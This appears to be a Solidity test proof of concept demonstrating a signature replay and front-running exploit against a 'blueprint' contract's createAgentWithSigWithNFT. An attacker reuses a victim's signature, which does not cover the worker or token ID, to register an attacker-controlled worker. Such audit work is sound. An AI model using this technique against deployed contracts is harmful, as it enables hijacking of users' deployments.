// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L02_r2 is ExhibitHarness {
    string constant BASE64_PROPOSAL = "base64Proposal";
    string constant SERVER_URL = "app.crestal.network";
    address constant ATTACKER = address(0xB0B);
    address constant ATTACKER_WORKER = address(0xBAD);
    address constant LEGIT_WORKER = address(0x1234);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address victim = vm.addr(0xA11CE);
        _setupNFT(victim);

        bytes32 projA = keccak256("projA");
        bytes32 projB = keccak256("projB");

        _beforeProbe(victim, projA);
        bytes32 reqB = _attack(projB);
        _assertWorker(reqB);
        _afterProbe(victim, projB);
    }

    function _setupNFT(address victim) private {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);
        nft.mint(victim, 3);
    }

    function _beforeProbe(address victim, bytes32 proj) private {
        (bytes memory sig,) = generateSignature(proj, BASE64_PROPOSAL, SERVER_URL);
        bytes memory data = abi.encodeCall(
            blueprint.createAgentWithSigWithNFT,
            (proj, BASE64_PROPOSAL, LEGIT_WORKER, SERVER_URL, sig, 1)
        );
        vm.prank(victim);
        bool ok = _probe("createAgentWithSigWithNFT", address(blueprint), data);
        assertTrue(ok, "legit before failed");
    }

    function _attack(bytes32 proj) private returns (bytes32) {
        (bytes memory sig,) = generateSignature(proj, BASE64_PROPOSAL, SERVER_URL);
        vm.prank(ATTACKER);
        return blueprint.createAgentWithSigWithNFT(
            proj, BASE64_PROPOSAL, ATTACKER_WORKER, SERVER_URL, sig, 2
        );
    }

    function _assertWorker(bytes32 req) private {
        (, address deployWorker) = blueprint.requestDeploymentStatus(req);
        assertEq(deployWorker, ATTACKER_WORKER, "worker not attacker");
    }

    function _afterProbe(address victim, bytes32 proj) private {
        // Victim's own legitimately signed request for the same project, with a
        // fresh tokenId and the intended worker. It would succeed if the attacker
        // had not front-run it with the replayed signature.
        (bytes memory sig,) = generateSignature(proj, BASE64_PROPOSAL, SERVER_URL);
        bytes memory data = abi.encodeCall(
            blueprint.createAgentWithSigWithNFT,
            (proj, BASE64_PROPOSAL, LEGIT_WORKER, SERVER_URL, sig, 3)
        );
        vm.prank(victim);
        bool ok = _probe("createAgentWithSigWithNFT", address(blueprint), data);
        assertFalse(ok, "legit after succeeded");
    }
}

